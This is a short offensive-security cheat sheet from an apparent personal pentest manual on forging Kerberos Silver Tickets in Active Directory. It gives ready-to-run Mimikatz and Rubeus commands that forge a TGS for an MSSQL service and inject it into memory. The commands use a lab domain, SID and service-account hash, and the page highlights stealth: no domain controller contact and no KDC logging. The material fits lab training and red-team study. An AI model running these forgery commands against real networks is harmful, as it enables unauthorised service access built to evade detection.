# 🥈 Silver Ticket (TGS Forgery)
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ AD_HUB]]

> [!TLDR]
> **WHEN:** You have the NTLM hash or AES key of a **service account** (the SPN's owner — e.g. MSSQLSvc, CIFS, HTTP, HOST) and want stealthy access to that one service without touching the DC.
>
> **FLOW:** GET SERVICE-ACCOUNT HASH → GET DOMAIN SID → FORGE TGS (`/target` + `/service`) → INJECT (`/ptt`) → ACCESS THAT SERVICE
>
> **PRIMARY CHECKS:** service-account NT hash · domain SID · target FQDN + SPN class · `kerberos::golden` (with `/target` `/service`) / `Rubeus silver`
>
> **GOAL:** Forge a Ticket Granting Service ticket for one service on one host. No DC contact means no KDC logging — the stealthiest Kerberos forgery.

---

> [!CHECK] **Silver Ticket (TGS Forgery)**
> - [ ] Forge a Kerberos Ticket Granting Service (TGS) to access a specific service on a specific host without ever contacting the Domain Controller.
> 
> > [!ATTENTION] Critical Requirement & Scope
> > - **Requirement**: Requires the NTLM hash (or AES key) of the **service account** (e.g., MSSQL, CIFS, HTTP, HOST), *not* the `krbtgt` account.
> > - **Scope**: Unlike a Golden Ticket, this does **not** grant domain-wide access. It only grants access to the targeted service on the targeted host.
> > - **Stealth**: Because it is forged locally and never requests a ticket from the KDC, it generates **no traffic to the Domain Controller**, making it highly stealthy.
> 
> > [!EXAMPLE] Mimikatz Execution
> > ```powershell
> > # Forge a TGS for a specific service (e.g., MSSQL) and inject it into memory (/ptt)
> > # Note: Mimikatz uses the 'kerberos::golden' module for both TGT and TGS forgery. 
> > # The addition of /target and /service flags is what makes it a Silver Ticket.
> > kerberos::golden /user:FakeAdmin /domain:inlanefreight.local /sid:S-1-5-21-3842939050-3880317879-2865463114 /target:ACADEMY-EA-MS01.inlanefreight.local /service:MSSQLSvc /rc4:2b576acbe6bcfda7294d6bd18041b8fe /id:500 /ptt
> > ```
> 
> > [!SUCCESS] Rubeus Alternative (Modern & Evasive)
> > ```powershell
> > # Forge and inject a Silver Ticket using Rubeus
> > Rubeus.exe silver /service:MSSQLSvc/ACADEMY-EA-MS01.inlanefreight.local /rc4:2b576acbe6bcfda7294d6bd18041b8fe /user:FakeAdmin /domain:inlanefreight.local /sid:S-1-5-21-3842939050-3880317879-2865463114 /ptt
> > ```
> 
> > [!QUESTION] Golden vs. Silver Ticket?
> > - **Golden Ticket** = Forges a **TGT** (requires `krbtgt` hash) → Grants access to *any* service in the domain.
> > - **Silver Ticket** = Forges a **TGS** (requires *service account* hash) → Grants access to *one specific service* on *one specific host*. No DC contact required.

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ AD_HUB]]  ·  Manual home → [[README]]

